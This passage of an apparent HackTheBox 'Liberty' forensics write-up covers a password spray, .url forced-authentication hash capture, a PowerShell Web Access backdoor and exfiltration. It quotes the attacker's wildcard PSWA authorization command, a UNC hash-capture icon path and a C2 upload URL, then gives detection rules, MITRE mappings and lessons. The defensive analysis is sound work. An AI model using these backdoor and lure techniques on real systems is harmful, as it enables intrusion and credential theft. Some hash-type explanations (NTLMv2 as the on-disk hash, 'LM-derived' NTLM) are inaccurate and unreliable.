| File | `C:\Users\k.texus\Desktop\Project Proposal\newproposal.txt` | Social engineering lure |
| File | `C:\ProjectArk\arkproj.zip` (684,315 bytes, deleted) | Exfil archive |
| Share | `\\LIBERYSV08\Proposal` (Everyone Full Control, misconfig) | Hash-capture vector |
| Share | `\\LIBERYSV08\ProjectArk` (attacker-created) | Post-compromise staging |
| Path | `\\192.168.189.129\%USERNAME%.icon` | UNC inside Proposal.url IconFile |
| URL | `http://argonaut.ark/proposal.html` | Fake proposal URL in Proposal.url |
| URL | `http://yourc2filemanager.cn/upload.php` | C2 upload endpoint |
| Feature | `WindowsPowerShellWebAccess` | Backdoor installed via Install-WindowsFeature |
| ACL | `Add-PswaAuthorizationRule -UserName * -ComputerName * -ConfigurationName *` | Wildcard PSWA authorization (severe misconfig) |

---

## Detection / Defense

| Control | What it Detects | Implementation |
|---|---|---|
| Password spray Sigma rule | 4625 events from one source with N>=5 distinct TargetUserName in <60s | `count distinct(TargetUserName) > 5 by IpAddress within 1m` |
| SMB null session monitoring | 4624 Type 3 with TargetUserName=ANONYMOUS LOGON | Alert any non-loopback anonymous SMB; block via `RestrictAnonymous=2` |
| Share permission audit | Shares with Everyone in DACL | Quarterly `Get-SmbShareAccess` audit; alert on Everyone in any path under user profiles |
| File-extension content inspection | `.url` files with IconFile= containing UNC paths | EDR file-write rule on `*.url` where content matches `IconFile=\\\\`; quarantine before user access |
| Egress SMB blocking | Outbound TCP/445 to any non-corp destination | Perimeter firewall rule; SMB outbound is almost never legitimate for endpoints |
| NetNTLMv2 outbound prevention | LM/NTLM authentication to non-domain hosts | GPO: `Network security: Restrict NTLM: Outgoing NTLM traffic to remote servers = Deny all` |
| New local account audit | 4720 with TargetUserName not in approved-account list | Auditd-equivalent SIEM rule; alert on every new local account creation |
| SAM V-structure analysis | Accounts with blank FullName field | Scheduled offline check against SAM (or live `Get-LocalUser` + filter); blank FullName on RID >= 1000 is suspicious |
| PSWA installation alert | 4697 (service installed) or feature-install events for `WindowsPowerShellWebAccess` | Server hardening: PSWA is rarely legitimately needed; alert on install |
| WinRM listener creation | New WinRM listeners on HTTP/HTTPS | `winrm enumerate winrm/config/listener` baseline; alert on deltas |
| RDP reconnect alert | TS-LocalSessionManager event 25 from new source IP | EventID 25 + source IP not in previously-seen list = potential session hijack |
| PSWA authorization rule audit | `Add-PswaAuthorizationRule` with wildcards in any field | Scheduled `Get-PswaAuthorizationRule` check; alert on `*` in UserName, ComputerName, or ConfigurationName |
| Browser history correlation | Server-class hosts with browser activity to non-internal domains | Servers should not have human web browsing; any external domain visited from a server's Edge/Chrome history is anomalous |
| File-creation in suspicious paths | New shares pointing to user profile directories | Alert on `LanmanServer\Shares` registry changes; user-profile paths as share roots are almost never legitimate |

MITRE ATT&CK Coverage:

- T1110.003 (Password Spraying) → password spray Sigma rule
- T1187 (Forced Authentication) → file-extension content inspection + egress SMB blocking
- T1021.001 (RDP) → RDP reconnect alert
- T1136.001 (Local Account) → new local account audit + SAM V-structure analysis
- T1505.003 (Server Software Component) → PSWA installation alert
- T1036.005 (Masquerading: Match Legitimate Name) → SAM V-structure analysis
- T1041 (Exfil Over C2 Channel) → browser history correlation + egress filtering

---

## Key Concepts

**Forced authentication via UNC-resolving file formats.** Several Windows file formats — `.url`, `.scf`, `.library-ms`, and certain `.lnk` variants — contain fields that accept UNC paths and trigger Windows Explorer to resolve those paths automatically when a folder containing the file is browsed. The `.url` format's `IconFile=` field is the canonical example. Explorer attempts to fetch the icon over SMB, performing a Net-NTLMv2 challenge-response with the viewing user's credentials. An attacker-controlled SMB listener (Responder, Inveigh, Impacket smbserver) captures the hash. The attack requires zero clicks on the file itself; merely opening the parent folder is sufficient. The `%USERNAME%` environment-variable expansion makes the technique even more elegant — the requested filename leaks the viewing user's identity along with their hash.

**Net-NTLMv2 vs NTLMv2 nomenclature.** These terms are often confused. **NTLMv2** is the on-disk password hash format derived from the user's plaintext password (stored in SAM or NTDS.dit). **Net-NTLMv2** (sometimes written `NetNTLMv2` or `NTLMv2 Response`) is the **network challenge-response** computed from the NTLMv2 hash plus a server challenge. Pass-the-hash attacks use NTLMv2; relay and offline cracking attacks use Net-NTLMv2. Hashcat mode 5600 is Net-NTLMv2; mode 1000 is NTLM (the older LM-derived hash). The Sherlock's hyphenated spelling (`Net-NTLMv2`) reflects the canonical academic form; tool documentation varies.

**SAM V-structure FullName as a legitimacy signal.** The SAM registry hive stores each local user account as two binary blobs: F (fixed-format account flags, RID, timestamps) and V (variable-length data including username, fullname, admin comment, user comment, and hashes). The V-structure begins with an array of 12-byte descriptors followed by a data region at offset 0xCC. Descriptor 1 is username, descriptor 2 is FullName, descriptor 3 is AdminComment. Legitimate accounts created via standard onboarding (Server Manager, AD-joined GPO, MDM) populate FullName and AdminComment. Attacker-created accounts almost always have blank values because the attacker doesn't know or care about the organization's naming conventions. A `regipy` or `samdump2` enumeration that shows RID >= 1000 with blank FullName is a high-confidence indicator of attacker activity.

**PowerShell Web Access (PSWA) as a backdoor primitive.** PSWA is a legitimate Windows Server feature that exposes a PowerShell console through an IIS web application at `https://<server>/pswa/`. Under the hood it tunnels PowerShell remoting (PSRP) over HTTPS, which itself runs on WinRM. The full install chain is `Install-WindowsFeature WindowsPowerShellWebAccess` → `Install-PswaWebApplication` (creates the IIS app + binds SSL) → `Add-PswaAuthorizationRule` (controls who can connect to what). The authorization rule supports wildcards in all three fields (`UserName`, `ComputerName`, `ConfigurationName`), and attackers consistently exploit this with `* * *` to grant any user the ability to PSRemote to any host under any session configuration. PSWA leaves three distinct evidence trails: PSWA Operational EVTX (session lifecycle events 769/770/776/784), IIS W3C logs (HTTP requests to `/pswa/`), and Security EVTX (Logon Type 3 events as the authenticated user). A server with no business need for browser-based PowerShell — which is most servers — should never have PSWA installed; the install event itself is the canonical detection.

**RDP session reconnect vs new session.** TerminalServices-LocalSessionManager Event ID 21 logs a new RDP session. Event ID 25 logs a reconnect to an existing disconnected session. The forensic difference is significant: reconnect inherits the prior user's running processes, mapped network drives, environment variables, and any in-memory authentication tokens. An attacker with cracked credentials who reconnects to a disconnected session bypasses authentication for any resource the prior user had open, including SSO-cached identity providers. Detecting reconnect activity from anomalous source IPs is a high-fidelity signal for credential compromise scenarios where the victim's prior session state matters.

**Masquerading by single-character insertion.** Attacker-created accounts that mimic real usernames take many forms. Visual substitution (Cyrillic а vs Latin a), case variation (Administrator vs administrator), and character insertion (`t.miami` → `t.minami`) all exploit the same psychological shortcut: analysts pattern-match on familiar shapes rather than reading character-by-character. The defense is to *not* anchor on naming similarity. The SAM V-structure FullName check inverts the naming-heuristic problem entirely: instead of asking "does this look like a real user," ask "did onboarding populate the standard fields." Attacker accounts fail the second test even when they pass the first.

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| Initial `evtx_dump -o xml` for Security.evtx, parsed with xmlstarlet | The XML output prefixes each event with `Record N\n` headers, making the file invalid as a single XML document. xmlstarlet rejected with "Start tag expected." Switched to `-o jsonl` and Python/jq |
| Assuming `t.minami` was a pre-existing compromised user (because IIS logs showed PSWA login as t.minami) | Reversed the chain — t.minami was the attacker-created persistence account, not a victim. SAM hive showed `pwd_set=2025-06-11T14:48:17` (during the attack), not a June 7 setup time |
| Assuming `t.miami` was the typosquat of `t.minami` based on visual similarity | Backwards. t.miami is the legitimate employee Tiana Miami (RID 1001, FullName populated, created June 7). t.minami is the attacker creation (RID 1005, blank FullName). The naming heuristic anchored on the wrong direction |
| Initial Q1 guess of 6 (counting all 4625 events from attacker IP) | Q1 specifically asks for failures *before successful credential identification*. The successful 4624 for v.hunter occurred at 14:35:56.401, after exactly 5 failures. The stray `user` 4625 at 14:43:21 was 7 minutes later and unrelated to the spray phase |
| Q7 submission as `NetNTLMv2` (no hyphen) | HTB normalized the expected answer to `Net-NTLMv2` with a hyphen. Both spellings are widely used in the field; HTB specifically wants the hyphenated form |
| Attempting to read `Proposal.url` and `newproposal.txt` directly from the user's Desktop | KAPE's target list did not include the Project Proposal folder contents. Files existed in $MFT but were not copied to the collection. Recovered via $MFT resident-data extraction |
| Looking for `notepad hosts` output by reading the hosts file | KAPE did not collect `Windows/System32/drivers/etc/`. The PowerShell history showed `notepad hosts` was run, but the resulting file modification is not preserved in this collection |
| Looking for t.miami Security 4624 events to answer Q17 (when "backdoor account confirmed access") | Q17's "previously identified user account" refers to t.minami (Q14), not t.miami. The PSWA login as t.minami at 14:54:55 is the confirmation event. The naming confusion compounded the analysis difficulty |

---

## Tools

| Tool | Purpose |
|---|---|
| `evtx_dump` (rust) | Convert EVTX to JSONL/XML for parsing |
| `jq` | JSONL stream processing for event filtering |
| `python3 + regipy` | Offline Windows registry hive parsing (SAM, SYSTEM, SOFTWARE, NTUSER.DAT) |
| `python3 + mft` (PyMftParser) | $MFT parsing, file enumeration, size totals |
| Custom Python ($I parser) | Recycle Bin metadata decoding |
| Custom Python ($MFT scanner) | Resident-data extraction from MFT records |
| `LnkParse3` | Windows shortcut (.lnk) parsing for Recent folder analysis |
| `sqlite3` | Browser history (Edge `History` is SQLite) |
| `xmlstarlet` | XML stream processing (only for cleanly-formatted XML, not evtx_dump output) |
| `impacket-secretsdump` | SAM/SYSTEM offline parsing for users + hashes |
| `samdump2` | Alternative SAM offline parser |

---

## Lessons Learned

1. **Read PowerShell history first, log files second.** `ConsoleHost_history.txt` is a flat plaintext file in every user profile, captures interactive PowerShell commands across reboots, and survives most attacker cleanup. In this case it answered Q15 and Q16 instantly and pre-staged the entire backdoor analysis. Always check it before opening any EVTX.

2. **The SAM V-structure FullName field is the strongest legitimacy signal for Windows local accounts.** Legitimate accounts created via standard onboarding always have populated FullName and Comment. Attacker accounts almost universally don't. This single check is more reliable than any naming-similarity heuristic. Pull it with `regipy` or `samdump2` on every Windows DFIR engagement.

3. **`evtx_dump -o jsonl` is the right output format for grep/jq workflows.** The default XML output emits Record N headers between events that make the file invalid as a single XML document. JSONL gives one well-formed object per line, parseable with `jq` or `json.loads()` in Python.

4. **$MFT entries store small files resident inside the 1024-byte record.** When KAPE-style collections miss specific files, the $MFT may still contain the full content of files under approximately 700 bytes. URL files, small text files, configuration snippets, and many forensically-relevant artifacts can be recovered via direct MFT inspection. Always pull $MFT when the user-facing files are missing.

5. **Naming-similarity heuristics mislead in both directions.** I initially read `t.miami` as a typosquat of `t.minami` and missed that `t.miami` was the legitimate employee. Visual similarity, character insertion, and case variation can attribute the masquerade to either direction. Anchor on structural metadata (RID creation time, FullName population, account flags) rather than name shape. The SAM V-structure check inverts the heuristic problem entirely.

6. **TerminalServices LocalSessionManager Event ID 25 is "reconnect," not "new session."** A reconnect inherits prior session state including running processes, mapped drives, and cached authentication tokens. Detecting reconnects from anomalous source IPs is a high-fidelity signal for credential compromise scenarios where the victim's working state matters.

7. **PSWA installation is the canonical detection point for that backdoor class.** PowerShell Web Access has narrow legitimate use cases (mostly remote admin in specific Microsoft-managed environments). On most servers, the install event itself (`Install-WindowsFeature WindowsPowerShellWebAccess` or feature-install EVTX events) is a high-confidence indicator of attacker activity. Combined with `Add-PswaAuthorizationRule * * *`, the configuration pattern is unmistakable.

8. **`.url` files weaponize Explorer's icon fetch without user interaction.** No click on the file is required — opening the parent folder triggers Explorer to resolve the `IconFile=` UNC path over SMB. Modern Windows still allows this by default. Egress TCP/445 filtering and `Restrict NTLM Outgoing` GPO settings are the defensive baseline; file-content inspection on `.url` writes is the detective complement.

---

## References

- [MITRE ATT&CK T1110.003 — Password Spraying](https://attack.mitre.org/techniques/T1110/003/)
- [MITRE ATT&CK T1187 — Forced Authentication](https://attack.mitre.org/techniques/T1187/)
- [MITRE ATT&CK T1021.001 — Remote Services: Remote Desktop Protocol](https://attack.mitre.org/techniques/T1021/001/)
- [MITRE ATT&CK T1136.001 — Create Account: Local Account](https://attack.mitre.org/techniques/T1136/001/)
- [MITRE ATT&CK T1505.003 — Server Software Component: Web Shell](https://attack.mitre.org/techniques/T1505/003/)
- [MITRE ATT&CK T1036.005 — Masquerading: Match Legitimate Name or Location](https://attack.mitre.org/techniques/T1036/005/)
- [MITRE ATT&CK T1041 — Exfiltration Over C2 Channel](https://attack.mitre.org/techniques/T1041/)
- [Microsoft Docs — PowerShell Web Access Installation and Configuration](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/web-access/install-and-use-powershell-web-access)
- [Microsoft Docs — Windows Security Event ID 4624](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-4624)
- [SANS DFIR — SAM hive structure reference](https://www.sans.org/posters/dfir-find-evil/)
- [Hashcat mode 5600 — Net-NTLMv2](https://hashcat.net/wiki/doku.php?id=example_hashes)

---

*HackTheBox — Liberty | Solved*
